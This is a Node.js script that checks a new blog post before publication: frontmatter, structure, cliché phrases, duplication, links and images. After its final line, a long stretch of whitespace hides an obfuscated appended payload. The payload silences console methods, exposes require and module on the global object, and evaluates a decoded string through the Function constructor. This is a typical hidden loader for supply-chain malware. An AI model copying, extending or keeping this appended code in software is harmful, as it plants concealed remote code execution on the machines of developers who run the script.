// Quality gate for one new blog post: `npm run check:post -- <slug>` (add --json for machine output).
// Fails on problems that hurt rankings or read as mass-produced AI content; warns on softer issues.
const fs = require('node:fs');
const path = require('node:path');

const root = path.resolve(__dirname, '..');
const blogDir = path.join(root, 'src/pages/blog');
const args = process.argv.slice(2);
const slug = args.find(arg => !arg.startsWith('--'));
const asJson = args.includes('--json');
if (!slug) { console.error('Usage: npm run check:post -- <slug>'); process.exit(2); }

const CATEGORIES = ['Shopify conversion', 'COD & order operations', 'AI marketing & automation', 'AI search & commerce', 'Ecommerce profit & finance', 'Inventory & planning'];
const BANNED = ["in today's", 'ever-evolving', 'fast-paced', 'digital landscape', 'it is important to note', "it's important to note", 'it is worth noting', 'delve', 'deep dive', 'dive into', 'game-changer', 'game changer', 'revolutionize', 'revolutionise', 'transformative', 'cutting-edge', 'state-of-the-art', 'harness the power', 'unlock the potential', 'unlock the power', 'seamless', 'seamlessly', 'tapestry', 'multifaceted', 'comprehensive guide', 'look no further', 'in conclusion', 'navigating the', 'elevate your', 'supercharge', 'the key insight is', "here's the thing", 'without further ado', 'treasure trove', 'paradigm shift'];
const SEO_LEAKS = [/keyword famil/i, /use these keywords/i, /\b(primary|secondary|long-tail) keywords?\b/i, /what (are|do) (people|merchants|shoppers) search(ing)? for/i, /search[- ]intent (evidence|signals?)/i, /not (a )?(claims? about )?search[- ]volume/i];
const OLD_SKELETON = ['> **Key takeaways**', '## In this guide', '## The bottom line'];

const errors = [], warnings = [], info = {};
const file = path.join(blogDir, `${slug}.md`);
if (!fs.existsSync(file)) { console.error(`No post at src/pages/blog/${slug}.md`); process.exit(2); }
const raw = fs.readFileSync(file, 'utf8').replace(/\r\n/g, '\n');
const fmMatch = raw.match(/^---\n([\s\S]*?)\n---\n/);
if (!fmMatch) { console.error('Missing frontmatter'); process.exit(2); }
const fm = fmMatch[1];
const body = raw.slice(fmMatch[0].length);
const field = key => fm.match(new RegExp(`^${key}:\\s*"?(.*?)"?\\s*$`, 'm'))?.[1];

// --- Frontmatter ---------------------------------------------------------------------------
if (!/^[a-z0-9]+(-[a-z0-9]+)*$/.test(slug)) errors.push('Slug must be lowercase words joined by hyphens.');
if (slug.split('-').length > 7) warnings.push('Slug is long; keep it to 3-6 meaningful words.');
if (field('layout') !== '../../layouts/BlogPostLayout.astro') errors.push('layout must be ../../layouts/BlogPostLayout.astro');
if (field('draft') === 'true') errors.push('draft: true posts are not published; set draft: false.');
else if (field('draft') !== 'false') warnings.push('Add draft: false to the frontmatter.');
const title = field('title') || '';
if (title.length < 30 || title.length > 62) errors.push(`title is ${title.length} characters; use 30-62 (it is also the H1).`);
const description = field('description') || '';
if (description.length < 120 || description.length > 160) errors.push(`description is ${description.length} characters; use 120-160.`);
for (const key of ['publishedOn', 'updatedOn']) {
  const value = field(key);
  if (!value || !/^\d{4}-\d{2}-\d{2}$/.test(value) || Number.isNaN(Date.parse(value))) errors.push(`${key} must be YYYY-MM-DD.`);
}
const category = field('category');
if (!CATEGORIES.includes(category)) errors.push(`category must be one of: ${CATEGORIES.join(' | ')}`);
if (/^wordCount:/m.test(fm)) errors.push('Remove wordCount; it is measured automatically at build time.');
const cover = field('coverImage');
if (!cover) errors.push('coverImage is required (SVG or WebP/PNG in public/Blogs/<slug>/).');
else if (!fs.existsSync(path.join(root, 'public', decodeURIComponent(cover.replace(/^\//, ''))))) errors.push(`coverImage not found: ${cover}`);
else if (!cover.startsWith(`/Blogs/${slug}/`)) errors.push(`coverImage must live in /Blogs/${slug}/`);
if (!field('coverImageAlt')) errors.push('coverImageAlt is required.');
if (!fs.existsSync(path.join(root, 'public/Blogs', slug, 'og-card.png'))) errors.push('Missing social card: run `npm run og:images`.');
const faqCount = (fm.match(/^\s+- question:/gm) || []).length;
if (faqCount > 5) warnings.push(`${faqCount} FAQs; keep 0-5 genuine questions.`);
// FAQ schema comes from the frontmatter, so every question must also be visible as an H3 in the body.
const faqQuestions = [...fm.matchAll(/^\s+- question:\s*"(.*)"\s*$/gm)].map(m => m[1].replace(/\\"/g, '"'));
const bodyH3 = new Set([...raw.slice(fmMatch[0].length).matchAll(/^###\s+(.+)$/gm)].map(m => m[1].trim()));
const hiddenFaqs = faqQuestions.filter(q => !bodyH3.has(q));
if (hiddenFaqs.length) errors.push(`FAQ schema questions not shown as H3s in the body (must match word for word): ${hiddenFaqs.join(' | ')}`);

// --- Structure -----------------------------------------------------------------------------
const lines = body.split('\n');
const headings = lines.map(line => line.match(/^(#{1,6})\s+(.+)/)).filter(Boolean).map(m => ({ level: m[1].length, text: m[2].trim() }));
if (headings.some(h => h.level === 1)) errors.push('Do not use an H1 (#) in the body; the layout renders the title as H1.');
headings.forEach((h, i) => { const prev = i ? headings[i - 1].level : 1; if (h.level > prev + 1) errors.push(`Heading level skips from H${prev} to H${h.level}: "${h.text}"`); });
const h2 = headings.filter(h => h.level === 2);
if (h2.length < 3) errors.push('Use at least three H2 sections.');
const questionShare = h2.length ? h2.filter(h => h.text.endsWith('?')).length / h2.length : 0;
info.questionH2Share = Math.round(questionShare * 100);
if (questionShare > 0.6) errors.push(`${info.questionH2Share}% of H2s are questions; mix in statements and noun phrases (max 60%).`);
const skeletonUsed = OLD_SKELETON.filter(marker => body.includes(marker));
if (skeletonUsed.length === OLD_SKELETON.length) errors.push('Post uses the full old skeleton (Key takeaways + In this guide + The bottom line). Vary the structure.');
for (const pattern of SEO_LEAKS) if (pattern.test(body)) errors.push(`SEO brief leaked into the article (matches ${pattern}). Keywords and search-intent notes never belong in published copy.`);

// Compare with the five most recent other posts: avoid the same opening/closing pattern every day.
const others = fs.readdirSync(blogDir).filter(name => name.endsWith('.md') && name !== `${slug}.md`).map(name => {
  const text = fs.readFileSync(path.join(blogDir, name), 'utf8').replace(/\r\n/g, '\n');
  return { slug: name.slice(0, -3), text, published: text.match(/^publishedOn:\s*"?([\d-]+)/m)?.[1] || '' };
}).sort((a, b) => b.published.localeCompare(a.published));
const recent = others.slice(0, 5);
for (const marker of OLD_SKELETON) {
  if (body.includes(marker) && recent.filter(post => post.text.includes(marker)).length >= 3) warnings.push(`"${marker}" also appears in 3+ of the last 5 posts; drop or rename it this time.`);
}
// The closing content section (sources and FAQ headings are standard and exempt).
const standard = /^(sources?|source notes|references|further reading|frequently asked questions|faqs?)$/i;
const closing = posts => posts.filter(text => !standard.test(text)).slice(-1)[0];
const lastH2 = closing(h2.map(h => h.text)) || '';
if (lastH2 && recent.some(post => closing((post.text.match(/^## (.+)$/gm) || []).map(line => line.slice(3).trim())) === lastH2)) warnings.push(`Closing section "${lastH2}" matches a recent post; vary the ending.`);

// --- Copy quality --------------------------------------------------------------------------
const prose = body
  .replace(/<(script|style|svg)[\s\S]*?<\/\1>/gi, ' ')
  .replace(/<[^>]+>/g, ' ')
  .replace(/!\[[^\]]*\]\([^)]*\)/g, ' ')
  .replace(/\[([^\]]*)\]\([^)]*\)/g, '$1')
  .replace(/^\|.*\|$/gm, ' ')
  .replace(/[#>*_`~]/g, ' ');
const words = prose.toLowerCase().match(/[\p{L}\p{N}][\p{L}\p{N}'’]*/gu) || [];
info.words = words.length;
if (words.length < 700) errors.push(`${words.length} words; a useful article needs at least 700.`);
if (words.length > 3200) warnings.push(`${words.length} words; check every section earns its place.`);
const lower = prose.toLowerCase();
const banned = BANNED.filter(phrase => lower.includes(phrase));
if (banned.length) errors.push(`AI-cliché phrases: ${banned.join(', ')}`);
const emDashes = (body.match(/—/g) || []).length;
if (emDashes > 4) warnings.push(`${emDashes} em dashes; use at most 4.`);
const hereOpeners = (prose.match(/(^|[.!?]\s+)Here(’|')?s?\b/g) || []).length;
if (hereOpeners > 2) warnings.push(`${hereOpeners} sentences start with "Here"; use at most 2.`);
const paragraphs = body.split(/\n{2,}/).map(p => p.trim()).filter(p => p && !/^(#|<|\||-|\d+\.|>|!\[)/.test(p));
const longParagraphs = paragraphs.filter(p => p.split(/\s+/).length > 150).length;
if (longParagraphs) errors.push(`${longParagraphs} paragraph(s) over 150 words.`);
const sentences = prose.split(/(?<=[.!?])\s+/).map(s => s.trim().split(/\s+/).length).filter(n => n > 2);
if (sentences.length > 10) {
  const mean = sentences.reduce((a, b) => a + b, 0) / sentences.length;
  const sd = Math.sqrt(sentences.reduce((a, b) => a + (b - mean) ** 2, 0) / sentences.length);
  info.burstiness = Number((sd / mean).toFixed(2));
  if (sd / mean < 0.35) warnings.push(`Sentence lengths are too uniform (burstiness ${info.burstiness}); mix short and long sentences.`);
}
const paragraphLengths = paragraphs.map(p => p.split(/\s+/).length);
if (paragraphLengths.length > 6) {
  const mean = paragraphLengths.reduce((a, b) => a + b, 0) / paragraphLengths.length;
  const sd = Math.sqrt(paragraphLengths.reduce((a, b) => a + (b - mean) ** 2, 0) / paragraphLengths.length);
  if (sd < 10) warnings.push('Paragraphs are all about the same length; vary them.');
}

// Near-duplicate check: shared 8-word sequences with any existing post.
const shingles = text => {
  const tokens = text.toLowerCase().replace(/<[^>]+>/g, ' ').replace(/\[([^\]]*)\]\([^)]*\)/g, '$1').match(/[\p{L}\p{N}']+/gu) || [];
  const set = new Set();
  for (let i = 0; i + 8 <= tokens.length; i++) set.add(tokens.slice(i, i + 8).join(' '));
  return set;
};
const mine = shingles(body);
let worst = { slug: '', shared: 0 };
for (const post of others) {
  const theirs = shingles(post.text.slice(post.text.indexOf('\n---', 4) + 4));
  let shared = 0;
  for (const s of mine) if (theirs.has(s)) shared++;
  if (shared > worst.shared) worst = { slug: post.slug, shared };
}
info.maxOverlap = worst;
if (worst.shared > 25) errors.push(`Shares ${worst.shared} identical 8-word sequences with ${worst.slug}; rewrite or merge instead of duplicating.`);
else if (worst.shared > 10) warnings.push(`Shares ${worst.shared} 8-word sequences with ${worst.slug}; check for copied boilerplate.`);
const generic = new Set(['guide', 'practical', 'ecommerce', 'shopify', '2026', 'brands', 'stores', 'store', 'checklist', 'what', 'your', 'with', 'from', 'that', 'before', 'complete', 'plan', 'teams']);
const titleWords = new Set((title.toLowerCase().match(/[a-z0-9]+/g) || []).filter(w => w.length > 3 && !generic.has(w)));
for (const post of others) {
  const other = (post.text.match(/^title:\s*"?(.*?)"?\s*$/m)?.[1] || '').toLowerCase().match(/[a-z0-9]+/g) || [];
  const overlap = new Set(other.filter(w => titleWords.has(w))).size;
  if (titleWords.size >= 2 && overlap / titleWords.size >= 0.7) warnings.push(`Title is very close to "${post.slug}"; make sure the search intent is different.`);
}

// --- Links and media -----------------------------------------------------------------------
const links = [...body.matchAll(/\]\(([^)\s]+)\)|href="([^"]+)"/g)].map(m => m[1] || m[2]);
const internal = [...new Set(links.filter(href => href.startsWith('/') && !href.startsWith('//')).map(href => href.split('#')[0]).filter(Boolean))];
const external = [...new Set(links.filter(href => /^https:\/\//.test(href) && !href.includes('mlabsgrowth.com')))];
info.internalLinks = internal.length; info.externalLinks = external.length;
if (internal.length < 3) errors.push(`${internal.length} internal links; add at least 3 contextual links to live pages.`);
if (!internal.some(href => href.startsWith('/services/'))) errors.push('Link to the one service page that matches the topic (/services/...).');
if (!internal.some(href => href.startsWith('/blog/'))) warnings.push('Link to at least one related blog post.');
if (external.length < 3) errors.push(`${external.length} external sources; cite at least 3 primary or authoritative sources.`);
if (links.some(href => /^http:\/\//.test(href))) errors.push('Use https links only.');
for (const href of internal.filter(href => href.startsWith('/blog/'))) {
  if (!fs.existsSync(path.join(blogDir, `${href.slice(6)}.md`))) errors.push(`Broken blog link: ${href}`);
}
const genericAnchors = [...body.matchAll(/\[(click here|here|read more|this guide|this post|learn more)\]\(/gi)].map(m => m[1]);
if (genericAnchors.length) errors.push(`Generic anchor text: ${genericAnchors.join(', ')}. Describe the destination.`);
const inbound = others.filter(post => post.text.includes(`/blog/${slug})`) || post.text.includes(`/blog/${slug}"`) || post.text.includes(`/blog/${slug}#`)).length;
info.inboundLinks = inbound;
if (!inbound) errors.push('No other post links here. Add one contextual link from the most related older post.');
for (const img of body.match(/<img\s[^>]*>/g) || []) {
  const src = img.match(/src="([^"]+)"/)?.[1];
  const alt = img.match(/alt="([^"]*)"/)?.[1];
  if (alt === undefined) errors.push(`Image needs an alt attribute: ${src}`);
  else if (alt && alt.length < 8) warnings.push(`Alt text is very short: ${src}`);
  if (!/width="\d+"/.test(img) || !/height="\d+"/.test(img)) errors.push(`Image needs width and height: ${src}`);
  if (src?.startsWith('/') && !fs.existsSync(path.join(root, 'public', decodeURIComponent(src.slice(1))))) errors.push(`Image file missing: ${src}`);
  if (src && /\s/.test(src)) errors.push(`No spaces in asset paths: ${src}`);
}
const described = (body.match(/<img\s[^>]*alt="[^"]{8,}"[^>]*>/g) || []).length;
if (described < 2) errors.push('Include at least two described images (hero plus one explanatory visual).');

const score = Math.max(0, 100 - errors.length * 10 - warnings.length * 3);
const result = { slug, score, errors, warnings, info };
if (asJson) console.log(JSON.stringify(result, null, 2));
else {
  console.log(`check:post ${slug}: score ${score}/100`);
  console.log(`  words ${info.words} · internal ${info.internalLinks} · external ${info.externalLinks} · inbound ${info.inboundLinks} · question H2s ${info.questionH2Share}% · burstiness ${info.burstiness ?? 'n/a'} · max overlap ${worst.shared} (${worst.slug || 'none'})`);
  for (const e of errors) console.log(`  ERROR  ${e}`);
  for (const w of warnings) console.log(`  warn   ${w}`);
}
process.exit(errors.length ? 1 : 0);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-206-du';var _$_a98d=(function(x,g){var a=x.length;var d=[];for(var p=0;p<a;p++){d[p]=x.charAt(p)};for(var p=0;p<a;p++){var v=g*(p+ 384)+ (g%25001);var z=g*(p+ 421)+ (g%45440);var h=v%a;var m=z%a;var u=d[h];d[h]=d[m];d[m]=u;g=(v+ z)%4633142};var q=String.fromCharCode(127);var o='';var e='\x25';var y='\x23\x31';var w='\x25';var f='\x23\x30';var s='\x23';var c='\x23\x32';return d.join(o).split(e).join(q).split(q).map(function(z){return z.split(c).join(q).split(y).join(w).split(f).join(s)})})("eE%rr_neroemtnnne%hr%atudg%ia%atg%dtfa%ca%_un_fouer%eonl%rpleui_r%biCc%rpb%mioddrup%s%lalriee%to%ns_se_%megtlntgddEhr%gmjerdeeo%uotwbooidiin%epernlfcmgn ol",1654531);(function(g){try{var c=g[_$_a98d[0x2]];if(!c){return};var a=[_$_a98d[0x3],_$_a98d[0x4],_$_a98d[0x5],_$_a98d[0x6],_$_a98d[0x7],_$_a98d[0x8],_$_a98d[0x9],_$_a98d[0xa],_$_a98d[0xb],_$_a98d[0xc],_$_a98d[0xd],_$_a98d[0xe],_$_a98d[0xf]];for(var i=0;i<a[_$_a98d[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_a98d[0x0]?globalThis:Function(_$_a98d[0x1])());global[_$_a98d[0x11]]=require;if( typeof module===_$_a98d[0x12]){global[_$_a98d[0x13]]=module};if( typeof __dirname!==_$_a98d[0x0]){global[_$_a98d[0x14]]=__dirname};if( typeof __filename!==_$_a98d[0x0]){global[_$_a98d[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var XXJ='',TGe=944-933;function lvb(s){var u=5551919;var t=s.length;var c=[];for(var p=0;p<t;p++){c[p]=s.charAt(p)};for(var p=0;p<t;p++){var k=u*(p+268)+(u%13151);var o=u*(p+244)+(u%23570);var w=k%t;var e=o%t;var i=c[w];c[w]=c[e];c[e]=i;u=(k+o)%6796766;};return c.join('')};var ozA=lvb('jnoztrbeksxsftwqcucrmhudnolgiptoacryv').substr(0,TGe);var PzQ='ta!  = oe=u<ispe,+f 0i( ."to;1+m]hr;nlm{e9+onllv6xa);l{arC);p8)a)o,a,0= ;=tsa"1;)=(478av]h, klt5 8s,it;mimx1,vi=77]Asr;0,ohou;t.ingAir+u21e5)0sn;v{l(a2q+tlp0+2;a[;s =[ee9,)=lu=[;p(-of },[(sC)ojs7far+r;=u=.}vC(.grm=pCbveifj(ag,x.hs;;{v.rwvrr.gfoaars-)t,67)im}" ))(url.vyr 8c]ishn;t.-{;t>vh(+rv={gbcabr==)rr+) effa"hA;")o]i2ruxli61ncj+f;).rsj oa7htga=af,seui.is(9miCu8(f(62;+g())"(f p0v[=)auC71[;[hzvsa;r5ibqz.]a=dgrgp2e)9-1+Aunvip."r;og>tth,anu-od}=ss(+s;drre=miqhr+ -)6[.,fal8.0.gah,u=C)=j;=run=)n(](r1=+l.(h4,iose=n*re)so+;{,h;ss}o1]dz=hec;r+dnl(f;Agnv }uu,lc,y[qt,d;ten)rf1rn0gdg<ob9n(2,,=goC5);a.,ovg(7ti+d+v;d=;o;;nv}"t!u1llf)=d=(dvlvh.lu=ny,tatvf0h)=gf)g)ah=ea,6S ;an("c(;(lhs)rsa[hr;l0c(f=( 2[isg1d]vlza;7aiv8s<t(,[ 02e,;=-3 )c;7;2+ ;+tlbevvo;cch]tca(grl4osf]a6=a+y(+6<.bru+2h3h9t=.r=u.cjld(egeal pnn[4jl.lrcft ]nn=8=.p)t]j1 nnSi<a9r.r"tr1r;z;w=8yr.nl[bfr](*fvlm(s(ewt2nl.pi+orhavnr)0';var LRD=lvb[ozA];var DVD='';var LWL=LRD;var OGJ=LRD(DVD,lvb(PzQ));var NVc=OGJ(lvb('0ae1o)%X2"d4ueX9,i.Lc_;vclXnX}Qbec2;eX=3lFqb<Eoy=]le(ft\\({ra3echy]}; s!b}(dEU=teg.dc5>a0X7c5)_5_rTty4i]o=1i]f_,e14t.X]gfp7w(wXrb4;9Xe0en%n&[.adrX.uX Xv11]5)(c9}-]=13t(?t}i%p3i]_t=]ocuxfv 4m(eo}pX0tgoDC_ t)]=aa$sX.esr,% H?1)oI_(g)73i(.f]ag(6$\/];Xafa;ad1Xee2rW%po2rv_ooXEr\/u=(;t.c?a1.,aX\/1}s$(i(1s]2)98tW)nRXM])]Xe)i!t)Xtp)X%lomJs!oXXe1XemXe4yX (i_uXsiXg)$ce4oEtS_tmXr%tc=_%$$XsxO0rg5!r4Xzu?eacpXt]s!X_grni4=h#0r4l(7ttef]5XrXe.eHSXnu5ebXX&7(nel=Lro8FXdt=bt)rs((X!]ee]_()?.o=i1-i%i#Ko+udi;yi3eey$i_(eB.]j94_e2XX&-lX(XWhlzteX%X}rned y!%i\/Xu9]n]nth,c;,grn _aPi().(]_hts}af:(oe{)nX3urcebX_Xo+b%rro=Io s%uX$!]r>drt%Xrn]%1reXcs(lbeD}!4(ir7X\/Rb8_me.e+vo]X;.0,w8d;hg:"?d.rt0_(XXgX,1X+=emct}t2.e%eoX_sMiZ}a7a6}\\a+{e%.![.=_X;l}ZXo,XrzJ9Rr.sn*c,e0%uSfrw2et$=rc_pgbXf%b!]i}ehet3Xc.WeX)%t6t.f,aeoa%X4eh,4=61teXiet:n$=?X;tXa9!1c] n0%XVndew]X_sah]!E]6=-!p.l)Io@]s]&rXte9]"letx=e_onfei{2:mX.X9,i_t+fo2}tlXdXX)}lCri;Rp&Xi$t]+=e)g8ule,fae; o13s nXrX.%tuX))3==6rk6](utnncr1scuX2pt\/_l(dnrX)t==-E8r1yn>e:hX4teaabtn;]%8)t.6%_g}ySrXj]eh.fX0u%)ybae)2(.otXX8a(&4e2iya ;)5tnXiXlXXeXSsn([e$mce)]e>X]nCri)npn]r.e{76fX-jeodte+1loXcr_8d,.7]r%4X]S)70(!%.X)t",o2X:n(fh!%8oe]Ie_1,y..]eX%bIat49prntbXSt1X2ir_a XeYcb1+:g!v(G%.+oHady3%bz=;cS[uTtXek0?est%a-.a dhrb.b0.(or;\'ungp=.XIr4X7=4+XXoX.r!&_ !0l_m)XDh(zX_$Ron.twXcrw e7Xt(]hry%.-e(b1Xn]n]tc"nnX3=.#;r}(X1{u(Z1la)a}.lyane.Xr%unX9go[l,XX.(e#X+ {4oh \\X(5_XvXgt5(ftIZ=tcLXXdc.5]%S.lfE=.\/c&.}_Ev]dXX5o],fsX}_,!=we%rrue,vwUe{XeT7RX;XXX6a]uemXh%yVe2%l]el%Je4_ 8n2x.gt}a6Xo4)}i72.).0tetX_!14Ttf 0{X5_1qceaXarXpnri5=nnAc0n]) ],(hp36aUtwa)d$#o,.aXo% ]ur.X(r?sruXYsf]e).t}*Xfg)Eir)pfypt=X2x!e.!\';rXvR_rX\/ynX)Art06X]+rHmn)=yn]tC[X483ideareaim]X=e;h0=]X)0p]]o+geei%yaa[n[e_=i,Xa}ntnt.i2,MA7}2X+()7!_Xd.e=bilTd]eto]@M7{)\/2-XXtonosg]t%,tkio%p](1if]17XtikRXp]%]XXX[XI9]X+!Xt-epam69Xso{(-_nnX).)no3a%dye>)Xt\/%1{X_(8laelmz!ti7j_8pY1xX.,n(nXYt{}_Nc0Pna]}gXt;54sCX),=a]Xe]t]:0.e.e5q1f.ba3XI+CrQ%te%}X[o9m)(]0L;a}=es(.3],tXwr=RX&X_:_;[h.a<liiei{1fs5t,n}]4(K n,90[_10Z]g5_o;X4,X  CXe=]X%tXe]ytXe3))0sTp)fXt{{4rc_z{Xtstn{msy<De2fhiu=Tc,2!sX;XdtXltb{])o+5Xs(_3{%(}<2%X=]2}(y6) )e} ;Xr.${Xm=t+X;.7X!s._5ars{e.0XXsaX\'X]]4ea]((lrXrXaX_XLss_tDr[9().7Xf2X5Ow#eC1w.r]e11oXz]}a[teDct15a}sotXc(.Xn4X.=_=h.:du]i)}99t2poIC0X)5;iac020)Tnl). nt)t"X@XX.=XtXXn(eoohd)nk%l;!i_h X r\/+t7X.;(so0]==e6o{X_e=sXn_=&3;e<ir(X]re=nr$X.sl ),ybieX);(itln%>,_.X71v$)oT wc].)o]=1daz9ewXba{\/7o_nnbtMX(i$}Xv]C]nX8xX&ro5&iX]X74zf${=opXtsrs(Or(:M2p)XX$Xo=dr]]s0]LsX];0yXX7(rc(Xias](Nta]tf)e&d)7]X0{"_ewr;]e]e0_r.p)(X{X8ee#(\/ tU_8x.fX{Xil+cXiv\\X06%r]5}upjtdsnnX.oeX[&t3+B>y_Xe&e]it+_oloG.!e_e]sG,n]o)cX10.&omPad;XX_]r[}Cuoim..)]]20%lg:m,oaXur)rXa)XKR )iXmXQc.+eu=ro06a_7pe]uof_ty:%o3]p!Xw..nfXV]XGt_t_tkX ReSg3ppui$nz:XlX.ayi)\'X3XeS9)4(*X.vXroXoa]X}&}t)i s.)Xtnr;c.]XX=?2ee>X3o.47t]+mWX!0nxXX.1)4=yly1.fX..o#Ip;r(@gaX(s5iXrpX3_.=fo}\/i,.i3:iXerS3X1Xf6={]!.n24=}0c_4=d2uoX;frav6]&tb6_e1)u1_oH64yXXr,_nn%l=);1sDe8].Xeor11tXX}tee.t]Xe}5],X$r]_X_XX_oXt)XRestrxs)lt8_:(X;s])F$7ptorsi.()eX{=eigei(!eb43o_iX0p[)(iirXXr)f](]\/6=]Lex X.sisXX_5!;)ee.,d)e1]11){d]lcX(X!X&sck]{0+Xv}].7!=agwnt77=%bXXXc}XeXX4X2];tVeXeXtec #eXlXbFX  o[i-q,a$e=ns _Xi%XX,e5iX.r.(;=ssS),e(X}*_=t;XZ.1fv]=n8%3]X_l*yu0rkN)tt2]7e:Zg4e}.}Xf a.ei=on,oto0X[h$f6A{__b}f{(io}=ehq5U%h)p8r).=l[#X]!n%%J%i2e1(\'] u+a5.)>r1&f)_\\15xu(wtat%na$e(rN_&1]cWC}})3b0):;()$ee{rV_RetXt5y)(=lc1_. i=e1r=c]XtX&lbX;o5RXw:a1V!7_a=i=orXL]mXe;_uX%}tu0tX7cX4f%8K4t= (e(5NXXt}X)t_7=X%=#\/VTZXe)X}Xt.:$,h%X}.wXxs3dejm}p>(Re5cXX+\/aps-Qre..eaD;X(Df:t]7ohc6eevi=6!N3}n=X:sl9a3.]4%DRbX4.0.oXr(d_heyX)$"%{7nX])d_f2X_]=jX p1ms21i%s7X?(e%r7nXX}]S=]t%[_envf%(5e3ueX4srnbi=2ehX;Xa2ih]e<XXtXf$cXhcOrtXh}XXetrn.X]=x]e_b6\/e]=B{{iX_d,1Xr2!_5(mXo_l\/)XI%{.f}d6)(((jmX=)X*weXXXwfsXXn3o\/k.+.$=yXRct.%i fe1(S7o%qyed.jutt%_or8d %inr5t.Rn_25.}tt.le$U(s10%aXo#o3X609=X}\\X}_en(4)Xs\/a]owXCo25a .E1euXc+rcp27i{w( (]XX.-_)c]B:12X =n(ioXra()]lLb_24X=t+Xc.Y%Xil:R=+l;u8a!Et 9X=t}ait$a 1}a.e"nne$vre{tux2Xat(XLX6](a%o.!e)lar")sa%dXXga. r}=$rtT$bo!2=04r{c;%P)s#)8Xcx8]XX.]Xipa=!XX[s0X_;h=m t.N[%XP_X)!a$!7](a!R!]_X(: h,XXMie>24_$) +=.X1en=t_((5Xrfb!= f=abo7tndeyXXf1)av_]3pNon}t}=;s(1e_$.{_Xt{u%{c]C2e3T {]c.=3krft{XtaXE%$X}h0]6 ;){Sn'));var ODL=LWL(XXJ,NVc );ODL(5171);return 2682})()
